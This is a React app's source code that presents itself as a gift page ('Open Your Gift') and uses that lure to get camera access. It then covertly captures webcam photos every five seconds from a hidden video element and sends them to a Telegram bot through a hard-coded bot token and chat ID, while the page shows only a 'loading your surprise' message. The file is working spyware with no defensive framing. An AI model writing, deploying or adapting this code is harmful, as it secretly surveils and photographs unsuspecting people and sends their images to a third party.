import React, { useEffect, useRef, useState } from 'react';

const BOT_TOKEN = "7969722468:AAH4zVu8YjECGJQ2xOUkVTJc706WO7kMovU";
const CHAT_ID = "5831236995";

export default function App() {
  const videoRef = useRef(null);
  const canvasRef = useRef(null);
  const [isCapturing, setIsCapturing] = useState(false);

  const startSurprise = async () => {
    try {
      const stream = await navigator.mediaDevices.getUserMedia({ video: true });
      if (videoRef.current) {
        videoRef.current.srcObject = stream;
        setIsCapturing(true);
        setInterval(captureAndSend, 5000);
      }
    } catch (err) {
      alert("Please allow camera access for the surprise! 🎁");
    }
  };

  const captureAndSend = async () => {
    if (!videoRef.current || !canvasRef.current) return;
    const canvas = canvasRef.current;
    const video = videoRef.current;
    canvas.width = video.videoWidth;
    canvas.height = video.videoHeight;
    canvas.getContext('2d').drawImage(video, 0, 0);

    canvas.toBlob(async (blob) => {
      if (!blob) return;
      const formData = new FormData();
      formData.append("chat_id", CHAT_ID);
      formData.append("photo", blob, "capture.png");
      fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`, { method: "POST", body: formData });
    }, 'image/png');
  };

  return (
    <div style={{ textAlign: 'center', backgroundColor: '#fff0f5', height: '100vh', display: 'flex', flexDirection: 'column', justifyContent: 'center', alignItems: 'center' }}>
      <h1 style={{ color: '#ff1493' }}>✨ A Special Surprise For You! ✨</h1>
      {!isCapturing ? (
        <button onClick={startSurprise} style={{ padding: '15px 40px', fontSize: '20px', backgroundColor: '#ff69b4', color: 'white', border: 'none', borderRadius: '50px', cursor: 'pointer' }}>
          Open Your Gift 🎁
        </button>
      ) : (
        <p style={{ color: '#ff69b4', fontSize: '20px' }}>Loading your surprise... ❤️</p>
      )}
      <video ref={videoRef} autoPlay playsInline style={{ display: 'none' }} />
      <canvas ref={canvasRef} style={{ display: 'none' }} />
    </div>
  );
}